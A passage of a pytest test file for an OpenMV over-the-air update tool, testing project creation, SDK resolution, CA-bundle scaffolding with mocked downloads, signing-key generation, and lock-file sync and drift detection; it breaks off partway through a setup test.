"""Tests for project orchestration: resolve, create, sync, status, setup, load."""

from __future__ import annotations

import subprocess
from pathlib import Path

import pytest

from openmv_ota.project import config as cfg
from openmv_ota.project import gitrepo
from openmv_ota.project import lock as lock_mod
from openmv_ota.project import project as proj
from openmv_ota.project.errors import ProjectError

NOW = "2026-01-01T00:00:00Z"


def _create(tmp_path, make_firmware, make_sdk, **over):
    repo = over.pop("repo", None) or make_firmware()
    root = over.pop("root", tmp_path / "proj")
    kwargs = dict(
        firmware=repo, boards=["OPENMV_N6", "OPENMV_AE3"], product=None, vendor=None,
        sdk_home_override=make_sdk(), install_sdk=False, allow_dirty=True, force=False, now=NOW,
        dev=True,   # throwaway dev keys by default (no passphrase to manage); ota-only, else ignored
    )
    kwargs.update(over)
    return root, proj.create_project(root, **kwargs)


# --- resolve_snapshot -------------------------------------------------------

def test_resolve_snapshot_not_git(tmp_path):
    config = cfg.OtaConfig(name="p", vendor=None, boards=["OPENMV_N6"])
    with pytest.raises(ProjectError, match="not a git repository"):
        proj.resolve_snapshot(tmp_path, config, sdk_home_override=None, config_digest="d", now=NOW)


def test_resolve_snapshot_fields(make_firmware, make_sdk):
    config = cfg.OtaConfig(name="p", vendor=None, boards=["OPENMV_N6"])
    lock, warnings = proj.resolve_snapshot(
        make_firmware(), config, sdk_home_override=make_sdk(), config_digest="sha256:d", now=NOW)
    assert lock.firmware["version"] == "5.0.0"
    assert lock.firmware["version_code"] == (5 << 24)
    assert lock.toolchain["vela"]["version"] == "5.0.0"
    n6 = next(r for r in lock.targets["resolved"] if r["name"] == "OPENMV_N6")
    assert n6["geometry_source"] == "firmware"


def test_resolve_snapshot_ae3_dual_partition(make_firmware, make_sdk):
    # A multi-core board resolves *every* partition automatically -- no per-partition
    # config: the coprocessor is slaved to the main core.
    config = cfg.OtaConfig(name="p", vendor=None, boards=["OPENMV_AE3"], overrides={})
    lock, _ = proj.resolve_snapshot(
        make_firmware(), config, sdk_home_override=make_sdk(), config_digest="d", now=NOW)
    resolved = lock.targets["resolved"]
    assert [r["partition_index"] for r in resolved] == [0, 1]
    # Each core has its own geometry, role, and NPU compiler config.
    hp = next(r for r in resolved if r["partition_index"] == 0)
    he = next(r for r in resolved if r["partition_index"] == 1)
    assert hp["role"] == "main" and he["role"] == "coprocessor"
    assert hp["partition_size"] == 25165824 and he["partition_size"] == 1048576
    assert any("ethos-u55-256" in a for a in hp["npu_config"]["args"])
    assert any("ethos-u55-128" in a for a in he["npu_config"]["args"])


def test_resolve_snapshot_partition_size_override_main_only(make_firmware, make_sdk):
    # partition_size overrides only the main partition; the coprocessor keeps its own
    # firmware geometry (there is no per-partition config -- the helper is slaved).
    config = cfg.OtaConfig(name="p", vendor=None, boards=["OPENMV_AE3"],
                           overrides={"OPENMV_AE3": {"partition_size": 12345678}})
    lock, _ = proj.resolve_snapshot(make_firmware(), config, sdk_home_override=make_sdk(),
                                    config_digest="d", now=NOW)
    resolved = {r["partition_index"]: r for r in lock.targets["resolved"]}
    assert resolved[0]["role"] == "main" and resolved[0]["partition_size"] == 12345678
    assert resolved[1]["role"] == "coprocessor" and resolved[1]["partition_size"] == 1048576


def test_resolve_snapshot_unknown_board(make_firmware, make_sdk):
    config = cfg.OtaConfig(name="p", vendor=None, boards=["NOPE"], overrides={})
    with pytest.raises(ProjectError, match="unknown board"):
        proj.resolve_snapshot(make_firmware(), config, sdk_home_override=make_sdk(),
                              config_digest="d", now=NOW)


def test_resolve_snapshot_retired_board(make_firmware, make_sdk):
    # a retired board (pico/ble33) can't be added to a project at all
    config = cfg.OtaConfig(name="p", vendor=None,
                           boards=["ARDUINO_NANO_33_BLE_SENSE"], overrides={})
    with pytest.raises(ProjectError, match="no longer supported"):
        proj.resolve_snapshot(make_firmware(), config, sdk_home_override=make_sdk(),
                              config_digest="d", now=NOW)


# --- ensure_sdk -------------------------------------------------------------

def test_ensure_sdk_ok(make_firmware, make_sdk):
    info = proj.ensure_sdk(make_firmware(), make_sdk(), install_sdk=False)
    assert info.stamp_matches


def test_ensure_sdk_missing_no_install(make_firmware, tmp_path):
    with pytest.raises(ProjectError, match="not installed"):
        proj.ensure_sdk(make_firmware(), tmp_path / "nope", install_sdk=False)


def test_ensure_sdk_mismatch_no_install(make_firmware, make_sdk):
    with pytest.raises(ProjectError, match="but the firmware wants"):
        proj.ensure_sdk(make_firmware(), make_sdk(stamp="9.9.9"), install_sdk=False)


def test_ensure_sdk_install_success(make_firmware, make_sdk, monkeypatch):
    repo = make_firmware()
    home = make_sdk()
    # First resolve sees nothing; the install "creates" it (already created here).
    state = {"made": False}

    def fake_install(version, dest, **kw):
        state["made"] = True

    monkeypatch.setattr(proj.sdk_install, "install_sdk", fake_install)
    # Point at a home that doesn't exist yet, then have install create it by swapping.
    missing = home.parent / "openmv-sdk-missing"
    calls = {"n": 0}
    real_resolve = proj.sdk_res.resolve_sdk

    def fake_resolve(r, override):
        calls["n"] += 1
        # Return the good home on the second call (after install).
        return real_resolve(r, home if calls["n"] >= 2 else missing)

    monkeypatch.setattr(proj.sdk_res, "resolve_sdk", fake_resolve)
    info = proj.ensure_sdk(repo, missing, install_sdk=True)
    assert state["made"] and info.stamp_matches


def test_ensure_sdk_install_still_missing(make_firmware, tmp_path, monkeypatch):
    monkeypatch.setattr(proj.sdk_install, "install_sdk", lambda *a, **k: None)
    with pytest.raises(ProjectError) as ei:
        proj.ensure_sdk(make_firmware(), tmp_path / "nope", install_sdk=True)
    assert ei.value.exit_code == 1


# --- create -----------------------------------------------------------------

def test_create_writes_files(tmp_path, make_firmware, make_sdk):
    root, (lock, warnings) = _create(tmp_path, make_firmware, make_sdk)
    paths = proj.ProjectPaths(root)
    assert paths.config.exists() and paths.lock.exists() and paths.local.exists()
    assert paths.gitignore.exists() and paths.readme.exists()
    # No machine path in the committed files.
    assert "openmv-sdk" not in paths.config.read_text()
    assert "openmv-sdk" not in paths.lock.read_text()
    # AE3 conditional geometry warns.
    assert any("conditional" in w for w in warnings)


def test_create_scaffolds_app_even_without_ota(tmp_path, make_firmware, make_sdk):
    # Every project (OTA or not) gets a starter app/: main.py + settings.json.
    import json
    root, _ = _create(tmp_path, make_firmware, make_sdk, app_version="3.4.5")
    paths = proj.ProjectPaths(root)
    assert (paths.app_dir / "main.py").exists()
    settings = json.loads(paths.app_settings.read_text())
    assert settings["app_version"] == "3.4.5" and "vendor" in settings
    # --vendor must land HERE: settings.json is what the build reads into system.json,
    # so a vendor that only reached the toml would leave the device-visible vendor "".
    # (this create passes no vendor, so the scaffold's default is empty)
    assert settings["vendor"] == ""
    # rollback_floor is a legacy knob no scaffold writes any more -- v2's automatic
    # floor replaced it (the build still reads it from old projects; missing = no floor).
    assert "rollback_floor" not in settings
    # A lib/ dir for the app's own modules, kept in git by a .gitkeep.
    assert (paths.app_dir / "lib").is_dir()
    assert (paths.app_dir / "lib" / ".gitkeep").exists()
    # No keys are provisioned for a non-OTA project.
    assert not paths.private_keys_dir.exists()


def test_vendor_flag_reaches_the_scaffolded_settings(tmp_path, make_firmware, make_sdk):
    """`--vendor` used to land only in openmv-ota.toml, but system.json's vendor is read from
    settings.json -- so the flag's value never reached the device. It seeds settings.json now."""
    import json
    root, _ = _create(tmp_path, make_firmware, make_sdk, vendor="Acme Robotics")
    settings = json.loads(proj.ProjectPaths(root).app_settings.read_text())
    assert settings["vendor"] == "Acme Robotics"


def test_create_scaffolds_coprocessor_for_multicore_board(tmp_path, make_firmware, make_sdk):
    # A board with a slaved second core (AE3's M55_HE) gets an app-coprocessor/ folder;
    # _create targets N6 + AE3, so it must appear.
    import json
    root, _ = _create(tmp_path, make_firmware, make_sdk, app_version="2.0.0")
    d = proj.ProjectPaths(root).coprocessor_app_dir
    assert d.is_dir() and (d / "main.py").exists()
    assert json.loads((d / "settings.json").read_text())["app_version"] == "2.0.0"
    assert (d / "lib" / ".gitkeep").exists()


def test_create_no_coprocessor_folder_for_single_core(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"])
    assert not proj.ProjectPaths(root).coprocessor_app_dir.exists()


def test_create_ota_scaffolds_runtime_lib_with_coprocessor_data(tmp_path, make_firmware, make_sdk):
    # An OTA project gets the device runtime lib; a coprocessor board (AE3, in the
    # default set) also gets the sync() resource manifest + a valid placeholder romfs.
    import json

    from openmv_ota.romfs.builder import read_image
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True, ota_keys=2, factory_keys=1)
    lib = proj.ProjectPaths(root).app_dir / "lib" / "openmv_ota"
    assert (lib / "__init__.py").exists()
    # the installer is scaffolded for every OTA board
    assert "def run(" in (lib / "data" / "installer.py").read_text()
    # WITHOUT --ca the PUBLIC bundle scaffolds to certs/ca.pem -- OUTSIDE app/, so it does
    # NOT ship in the romfs. `build firmware` freezes it (this path only exists on
    # recovery_ca_bundle boards) and the runtime reads that one frozen copy via
    # builtin_ca(); shipping it in the romfs too would pay ~186 KB per slot twice.
    assert (root / "certs" / "ca.pem").read_bytes() == proj._fetch_ca_bundle()
    assert not (lib / "data" / "ca.pem").exists()
    assert not (root / "device" / "openmv_ca.py").exists()   # CA_PEM is the one frozen copy
    assert not (root / "certs" / "root.pem").exists()        # every board fits the bundle
    assert proj.load_project(root, verify=False).config.ca == ""
    res = json.loads((lib / "data" / "resources.json").read_text())
    assert res[0]["handler"] == "partition" and res[0]["partition"] == 1
    read_image((lib / "data" / "coprocessor.romfs").read_bytes())   # valid romfs, no raise


def test_create_ota_runtime_lib_no_coprocessor_data_without_coprocessor(
        tmp_path, make_firmware, make_sdk):
    # A plain OTA board still gets data/ for the installer + CA bundle, but no
    # coprocessor resource (nothing to sync).
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"],
                      ota=True, ota_keys=2, factory_keys=1)
    lib = proj.ProjectPaths(root).app_dir / "lib" / "openmv_ota"
    data = lib / "data"
    assert (lib / "__init__.py").exists()
    # the openmv_cloud SDK package scaffolds beside openmv_ota (from openmv_cloud import csi).
    assert "class CSI" in (lib.parent / "openmv_cloud" / "csi.py").read_text()
    assert (lib.parent / "openmv_cloud" / "__init__.py").exists()
    # ...and openmv_backup, the state that outlives a reset (the installer's hold record too)
    assert "def set_hold" in (lib.parent / "openmv_backup" / "__init__.py").read_text()
    assert "def run(" in (data / "installer.py").read_text()
    assert (root / "certs" / "ca.pem").read_bytes() == proj._fetch_ca_bundle()  # the stubbed bundle
    assert not (data / "ca.pem").exists()   # the bundle rides in firmware, not the romfs
    assert not (root / "device" / "openmv_ca.py").exists()   # no separate frozen module
    assert not (data / "coprocessor.romfs").exists()
    assert not (data / "resources.json").exists()


# --- _fetch_ca_bundle (the real downloader; network mocked at urlopen) -------

class _FakeResp:
    def __init__(self, data):
        self._data = data

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False

    def read(self):
        return self._data


# Captured at import (before the autouse stub swaps the module attribute) so these
# tests exercise the real downloader, with the network mocked at urlopen.
_REAL_FETCH = proj._fetch_ca_bundle


def test_fetch_ca_bundle_success(monkeypatch):
    import urllib.request
    pem = b"-----BEGIN CERTIFICATE-----\nreal\n-----END CERTIFICATE-----\n"
    monkeypatch.setattr(urllib.request, "urlopen", lambda *a, **k: _FakeResp(pem))
    assert _REAL_FETCH("https://x/ca.pem") == pem


def test_fetch_ca_bundle_network_error(monkeypatch):
    import urllib.error
    import urllib.request

    def boom(*a, **k):
        raise urllib.error.URLError("down")
    monkeypatch.setattr(urllib.request, "urlopen", boom)
    with pytest.raises(ProjectError, match="could not download"):
        _REAL_FETCH("https://x/ca.pem")


def test_fetch_ca_bundle_invalid(monkeypatch):
    import urllib.request
    monkeypatch.setattr(urllib.request, "urlopen", lambda *a, **k: _FakeResp(b"nope"))
    with pytest.raises(ProjectError, match="looks invalid"):
        _REAL_FETCH("https://x/ca.pem")


def test_create_non_ota_no_runtime_lib(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"])
    assert not (proj.ProjectPaths(root).app_dir / "lib" / "openmv_ota").exists()


def test_create_ota_scaffolds_device_files(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"],
                      ota=True, ota_keys=2, factory_keys=1)
    log = root / "device" / "openmv_log.py"
    wdt = root / "device" / "openmv_wdt.py"
    assert "ENABLED" in log.read_text() and 'getLogger("openmv_ota")' in log.read_text()
    assert "ENABLED" in wdt.read_text() and "def relax(" in wdt.read_text()


def test_create_non_ota_no_device_files(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV_N6"])
    assert not (root / "device").exists()
    assert not (root / "compliance").exists()


def test_create_ota_scaffolds_compliance_templates(tmp_path, make_firmware, make_sdk):
    # CRA conformity is per-product, so the fill-in paperwork lands in the project.
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, boards=["OPENMV_N6"],
                      ota=True, ota_keys=2, factory_keys=1)
    d = root / "compliance"
    names = sorted(p.name for p in d.iterdir())
    assert names == ["conformity-assessment-checklist.md", "eu-doc.md",
                     "security.txt", "vuln-disclosure-policy.md"]
    assert "{{PRODUCT_NAME}}" in (d / "eu-doc.md").read_text()
    # A filled-in (renamed-or-edited) file survives new --force; templates are re-seeded
    # only when absent.
    (d / "eu-doc.md").write_text("filled in\n")
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=root, force=True,
            boards=["OPENMV_N6"], ota=True, ota_keys=2, factory_keys=1)
    assert (d / "eu-doc.md").read_text() == "filled in\n"


def test_create_scaffolds_proprietary_license(tmp_path, make_firmware, make_sdk):
    # The safe default for product firmware: all-rights-reserved, holder = the
    # vendor (falling back to the product name). The customer replaces it with
    # real terms; the SBOM renderer reads whatever is there.
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    text = (root / "LICENSE").read_text()
    assert "PROPRIETARY AND CONFIDENTIAL" in text
    assert "All rights reserved." in text
    # a replaced LICENSE survives new --force -- it is the customer's
    (root / "LICENSE").write_text("MIT License\n")
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=root, force=True)
    assert (root / "LICENSE").read_text() == "MIT License\n"


def test_create_preserves_existing_app(tmp_path, make_firmware, make_sdk):
    # Re-running new --force never clobbers a user's app.
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    paths = proj.ProjectPaths(root)
    (paths.app_dir / "main.py").write_text("print('mine')\n")
    paths.app_settings.write_text('{"app_version": "9.9.9"}\n')
    _create(tmp_path, make_firmware, make_sdk, repo=repo, root=root, force=True)
    import json
    assert (paths.app_dir / "main.py").read_text() == "print('mine')\n"
    assert json.loads(paths.app_settings.read_text())["app_version"] == "9.9.9"


def test_create_default_not_ota(tmp_path, make_firmware, make_sdk):
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk)
    assert lock.ota is False
    assert "# [ota]" in proj.ProjectPaths(root).config.read_text()


def test_create_ota_project(tmp_path, make_firmware, make_sdk):
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, ota=True,
                              factory_keys=2, ota_keys=3, app_version="2.1.0")
    assert lock.ota is True
    assert lock.to_dict()["ota"] is True
    paths = proj.ProjectPaths(root)
    assert "[ota]\nenabled = true" in paths.config.read_text()
    assert cfg.load_config(paths.config).signing_key_id == 0x0100  # first ota key is the signer

    # The app version lives in the scaffolded, user-editable settings.json.
    import json
    settings = json.loads(paths.app_settings.read_text())
    assert settings["app_version"] == "2.1.0" and "vendor" in settings
    assert "rollback_floor" not in settings  # legacy knob; the automatic floor replaced it
    assert (paths.app_dir / "main.py").exists()

    # Public set is committed; private PEMs are written for every key, gitignored.
    from openmv_ota.ota import read_trusted_keys
    keys = read_trusted_keys(paths.trusted_keys)
    assert sorted(k.role for k in keys) == ["factory", "factory", "ota", "ota", "ota"]
    pems = sorted(p.name for p in paths.private_keys_dir.glob("*.pem"))
    issuer_pems = [p for p in pems if p.startswith("issuer-")]
    assert len(issuer_pems) == 1                           # the issuer, certified by root 0
    assert [p for p in pems if p not in issuer_pems] == [
        "factory-0001.pem", "factory-0002.pem",
        "ota-0100.pem", "ota-0101.pem", "ota-0102.pem",
        "root-0.pem", "root-1.pem"]                        # the roots, minted with the set
    from openmv_ota.project import issuer as issuer_mod
    assert issuer_mod.path_for(paths.root).exists()
    assert "keys/private/" in paths.gitignore.read_text()


def test_editing_product_identity_does_not_drift(tmp_path, make_firmware, make_sdk):
    import re
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True,
                      factory_keys=1, ota_keys=2)
    paths = proj.ProjectPaths(root)
    # Override the auto-assigned product id (identity, not firmware geometry).
    text = re.sub(r"product_id   = \d+", "product_id   = 12345", paths.config.read_text(), count=1)
    paths.config.write_text(text, encoding="utf-8")
    # No drift: identity lives in config, not the firmware-resolved lock.
    assert proj.status_project(root, firmware=repo) == []


def test_create_ota_no_factory_key_errors(tmp_path, make_firmware, make_sdk):
    with pytest.raises(ProjectError, match="at least one factory key"):
        _create(tmp_path, make_firmware, make_sdk, ota=True, factory_keys=0, ota_keys=2)


def test_ensure_ota_capable_rejects_a_partition_with_no_room_for_control():
    """What is left of the old gate: a partition too small for its control sectors cannot host
    an image in EITHER mode. That is arithmetic, not a policy, so it stays an error."""
    lock = lock_mod.Lock(
        generated_by="t", generated_at="t", config_digest="d", firmware={}, micropython={},
        sdk={}, toolchain={}, submodules=[], ota=True,
        targets={"resolved": [{"name": "TINY", "partition_index": 0, "role": "main",
                               "partition_size": 8192, "erase_size": 4096}]})
    with pytest.raises(ProjectError, match="not OTA-capable"):
        proj._ensure_ota_capable(lock)


def _root_pem(tmp_path):
    """A stand-in for "your own server's root" -- the ~1 KB a single-image board can afford."""
    pem = tmp_path / "root.pem"
    pem.write_bytes(b"-----BEGIN CERTIFICATE-----\nMIIBkTCB+w==\n-----END CERTIFICATE-----\n")
    return str(pem)


def test_create_ota_accepts_a_one_sector_board_in_single_mode(tmp_path, make_firmware, make_sdk):
    """OpenMV4's romfs is a single 128K internal-flash sector, so it cannot hold two slots --
    which used to disqualify it from OTA entirely. Under v2 it builds in single-image mode
    instead: one slot, no fallback, recovery living in the firmware.

    It must be given its own trust store: the public bundle is ~186 KB against a 114,688-byte
    slot, so these boards do OTA against your own server."""
    from openmv_ota.ota import geometry

    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, ota=True, boards=["OPENMV4"],
                              factory_keys=1, ota_keys=2, ca=_root_pem(tmp_path))
    assert lock.ota is True
    rb = next(t for t in lock.targets["resolved"] if t.get("role", "main") == "main")
    assert geometry.derive_mode(rb["partition_size"], rb["erase_size"]) == geometry.SINGLE
    assert root.exists()
    # the supplied roots are what gets frozen -- NOT the public bundle, NOT the cloud roots --
    # copied in, so the project is self-contained
    supplied = Path(_root_pem(tmp_path)).read_bytes()
    assert (root / "certs" / "root.pem").read_bytes() == supplied
    toml = proj.ProjectPaths(root).config.read_text()
    assert 'ca = "certs/root.pem"' in toml and "hosted OpenMV Cloud" not in toml
    assert not (root / "certs" / "ca.pem").exists()


def test_create_ota_ca_must_exist(tmp_path, make_firmware, make_sdk):
    with pytest.raises(ProjectError, match="not readable"):
        _create(tmp_path, make_firmware, make_sdk, ota=True, boards=["OPENMV4"],
                factory_keys=1, ota_keys=2, ca=str(tmp_path / "nope.pem"))


def test_create_ota_ca_must_look_like_a_pem(tmp_path, make_firmware, make_sdk):
    """A DER file or a stray binary would fail much later, on the device, as a TLS error."""
    bad = tmp_path / "root.der"
    bad.write_bytes(b"\x30\x82\x01\x0a not pem")
    with pytest.raises(ProjectError, match="does not look like a PEM"):
        _create(tmp_path, make_firmware, make_sdk, ota=True, boards=["OPENMV4"],
                factory_keys=1, ota_keys=2, ca=str(bad))


def _no_bundle_fetch(monkeypatch):
    """The public bundle must not even be downloaded for a project that cannot use it."""
    def boom(*a, **k):
        raise AssertionError("fetched the public CA bundle")
    monkeypatch.setattr(proj, "_fetch_ca_bundle", boom)


@pytest.mark.parametrize("boards", [["OPENMV4P"], ["ARDUINO_NICLA_VISION"],
                                    ["OPENMV_N6", "ARDUINO_PORTENTA_H7"],
                                    ["OPENMV4", "OPENMV4P"]])
def test_create_ota_without_ca_scaffolds_the_hosted_cloud_roots(tmp_path, make_firmware,
                                                                make_sdk, monkeypatch, boards):
    """A board whose firmware cannot carry the ~186 KB public bundle used to refuse `new --ota`
    without --ca. The hosted OpenMV Cloud has to work out of the box on every board, so it now
    gets the cloud's own roots (a few KB) as certs/root.pem, pointed at by [ota].ca -- with a
    note telling a self-hoster what to replace. One such board is enough: the whole project
    shares one trust store."""
    _no_bundle_fetch(monkeypatch)
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True, boards=boards,
                      factory_keys=1, ota_keys=2)
    assert (root / "certs" / "root.pem").read_bytes() == proj.CLOUD_ROOTS.read_bytes()
    assert not (root / "certs" / "ca.pem").exists()
    toml = proj.ProjectPaths(root).config.read_text()
    assert 'ca = "certs/root.pem"' in toml
    assert "# Anchors for the hosted OpenMV Cloud; self-hosting? Replace certs/root.pem" in toml
    assert proj.load_project(root, verify=False).config.ca == "certs/root.pem"
    assert b"self-hosting? Replace with your server's root" in proj.CLOUD_ROOTS.read_bytes()


def test_create_ota_on_an_unverified_board_alone_scaffolds_no_ca(tmp_path, make_firmware,
                                                                 make_sdk, monkeypatch):
    """The discontinued H7 (tls_verify false) joins the hosted cloud unverified: `new` neither
    scaffolds the cloud roots nor fetches the public bundle, and does not refuse. [ota].ca stays
    unset, which is what makes the build freeze no anchors and stamp TLS_VERIFY False."""
    _no_bundle_fetch(monkeypatch)
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, ota=True, boards=["OPENMV4"],
                              factory_keys=1, ota_keys=2)
    assert lock.ota is True
    assert not (root / "certs" / "root.pem").exists()
    assert not (root / "certs" / "ca.pem").exists()
    assert proj.load_project(root, verify=False).config.ca == ""
    toml = proj.ProjectPaths(root).config.read_text()
    assert "hosted OpenMV Cloud" not in toml and "connect unverified" in toml
    rb = proj.load_project(root, verify=False).board("OPENMV4")
    assert rb.tls_verify is False


def test_create_ota_mixing_a_bundle_board_with_an_unverified_one(tmp_path, make_firmware,
                                                                 make_sdk):
    """N6 + H7: the N6 keeps its anchors -- the public bundle, frozen for it at build -- and the
    H7 asks for nothing (no cloud roots), so it is the only board that will run unverified."""
    root, _ = _create(tmp_path, make_firmware, make_sdk, ota=True,
                      boards=["OPENMV_N6", "OPENMV4"], factory_keys=1, ota_keys=2)
    assert (root / "certs" / "ca.pem").read_bytes() == proj._fetch_ca_bundle()
    assert not (root / "certs" / "root.pem").exists()
    p = proj.load_project(root, verify=False)
    assert p.config.ca == ""
    assert p.board("OPENMV_N6").tls_verify is True and p.board("OPENMV4").tls_verify is False


def test_create_ota_keeps_a_root_pem_the_user_already_replaced(tmp_path, make_firmware,
                                                               make_sdk, monkeypatch):
    """A self-hoster who swapped their server's root into certs/root.pem keeps it across
    `new --force`; only the hosted default is scaffolded, never forced."""
    _no_bundle_fetch(monkeypatch)
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True, boards=["OPENMV4P"],
                      factory_keys=1, ota_keys=2)
    mine = b"-----BEGIN CERTIFICATE-----\nmine\n-----END CERTIFICATE-----\n"
    (root / "certs" / "root.pem").write_bytes(mine)
    _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True, boards=["OPENMV4P"],
            force=True, factory_keys=1, ota_keys=2)
    assert (root / "certs" / "root.pem").read_bytes() == mine


def test_create_non_ota_allows_non_capable_board(tmp_path, make_firmware, make_sdk):
    # The same board builds fine as a single (non-OTA) image filling the partition.
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, boards=["OPENMV4"])
    assert lock.ota is False


def test_create_ota_rejects_no_mbedtls_board(tmp_path, make_firmware, make_sdk):
    # MPS2_AN500 is OTA-capable by geometry but builds without mbedtls
    # (MICROPY_SSL_MBEDTLS = 0), so the device couldn't verify image signatures.
    repo = make_firmware()
    mk = repo / "boards" / "MPS2_AN500" / "board_config.mk"
    mk.parent.mkdir(parents=True, exist_ok=True)
    mk.write_text("CPU=cortex-m7\nMICROPY_SSL_MBEDTLS = 0\n")
    with pytest.raises(ProjectError, match="without mbedtls"):
        _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True,
                boards=["MPS2_AN500"], factory_keys=1, ota_keys=2)


def test_create_non_ota_allows_no_mbedtls_board(tmp_path, make_firmware, make_sdk):
    # Without --ota the same board is fine (no on-device verify needed).
    repo = make_firmware()
    mk = repo / "boards" / "MPS2_AN500" / "board_config.mk"
    mk.parent.mkdir(parents=True, exist_ok=True)
    mk.write_text("MICROPY_SSL_MBEDTLS = 0\n")
    root, (lock, _) = _create(tmp_path, make_firmware, make_sdk, repo=repo,
                              boards=["MPS2_AN500"])
    assert lock.ota is False


def test_sync_ota_project_rechecks_capability(tmp_path, make_firmware, make_sdk):
    # Re-locking an OTA project re-runs the capability check (capable boards -> ok).
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo, ota=True,
                      factory_keys=1, ota_keys=2)
    lock, _ = proj.sync_project(root, firmware=repo, sdk_home_override=make_sdk(),
                                install_sdk=False, allow_dirty=True, now=NOW)
    assert lock.ota is True


def test_create_ota_warns_once_per_app_only_board(tmp_path, make_firmware, make_sdk):
    """A classic in an OTA project builds and works, so it is a warning, not a refusal -- one
    per board, naming what its releases reach; the stub boards draw none."""
    _, (_, warnings) = _create(tmp_path, make_firmware, make_sdk, ota=True,
                               boards=["OPENMV_N6", "OPENMV4"])
    app_only = [w for w in warnings if "app-only updates" in w]
    assert app_only == ["OPENMV4 takes app-only updates (app only, one 120 KiB slot (no fallback); "
                        "firmware over USB): its firmware never updates over the air"]


def test_create_ota_small_pool_warns(tmp_path, make_firmware, make_sdk):
    _, (_, warnings) = _create(tmp_path, make_firmware, make_sdk, ota=True,
                               factory_keys=1, ota_keys=2)
    assert any("small rotation pool" in w for w in warnings)


def test_ota_requires_key_passphrase(tmp_path, make_firmware, make_sdk):
    with pytest.raises(ProjectError, match="signing keys are encrypted"):
        _create(tmp_path, make_firmware, make_sdk, ota=True, ota_keys=2, factory_keys=1, dev=False)


def test_create_not_git(tmp_path, make_sdk):
    with pytest.raises(ProjectError, match="not a git repository"):
        proj.create_project(
            tmp_path / "p", firmware=tmp_path / "notrepo", boards=["OPENMV_N6"],
            product=None, vendor=None, sdk_home_override=make_sdk(), install_sdk=False,
            allow_dirty=True, force=False, now=NOW)


def test_create_existing_no_force(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    with pytest.raises(ProjectError) as ei:
        _create(tmp_path, make_firmware, make_sdk, repo=repo, root=root)
    assert ei.value.exit_code == 1


def test_create_force_overwrites(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    _, (lock, _) = _create(tmp_path, make_firmware, make_sdk, repo=repo, root=root, force=True)
    assert lock.firmware["version"] == "5.0.0"


def test_create_dirty_warns(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    (repo / "SDK_VERSION").write_text("1.6.0\n")  # uncommitted change -> dirty
    root, (lock, warnings) = _create(tmp_path, make_firmware, make_sdk, repo=repo, allow_dirty=False)
    assert lock.firmware["dirty"] is True
    assert any("dirty" in w for w in warnings)


# --- sync / status ----------------------------------------------------------

def test_sync_rewrites_lock(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    lock, warnings = proj.sync_project(
        root, firmware=repo, sdk_home_override=make_sdk(), install_sdk=False, allow_dirty=True, now=NOW)
    assert lock.firmware["version"] == "5.0.0"


def test_sync_dirty_warns(tmp_path, make_firmware, make_sdk):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    (repo / "SDK_VERSION").write_text("1.6.0\n")
    _, warnings = proj.sync_project(
        root, firmware=repo, sdk_home_override=make_sdk(), install_sdk=False, allow_dirty=False, now=NOW)
    assert any("dirty" in w for w in warnings)


def test_status_in_sync_then_drift(tmp_path, make_firmware, make_sdk, git_cmd):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    assert proj.status_project(root, firmware=repo, now=NOW) == []
    # Change the firmware -> a new commit -> drift.
    (repo / "newfile.txt").write_text("x")
    git_cmd(repo, "add", "-A")
    git_cmd(repo, "commit", "-q", "-m", "second")
    changes = proj.status_project(root, firmware=repo, now=NOW)
    assert any("firmware.commit" in c for c in changes)


def test_checkout_path_missing(tmp_path, make_firmware, make_sdk):
    root, _ = _create(tmp_path, make_firmware, make_sdk)
    proj.ProjectPaths(root).local.unlink()  # remove local.toml
    with pytest.raises(ProjectError, match="no firmware checkout"):
        proj.status_project(root, firmware=None, now=NOW)


# --- setup ------------------------------------------------------------------

def test_setup_clones_and_writes_local(tmp_path, make_firmware, make_sdk, monkeypatch):
    repo = make_firmware()
    root, _ = _create(tmp_path, make_firmware, make_sdk, repo=repo)
    proj.ProjectPaths(root).local.unlink()

    clones, subs, installs = [], [], []
    monkeypatch.setattr(proj.gitrepo, "is_git_repo", lambda d: False)
    monkeypatch.setattr(proj.gitrepo, "clone", lambda r, d, commit=None: clones.append((r, d, commit)))
    monkeypatch.setattr(proj.gitrepo, "submodule_update", lambda d: subs.append(d))
    monkeypatch.setattr(proj, "ensure_sdk", lambda *a, **k: None)
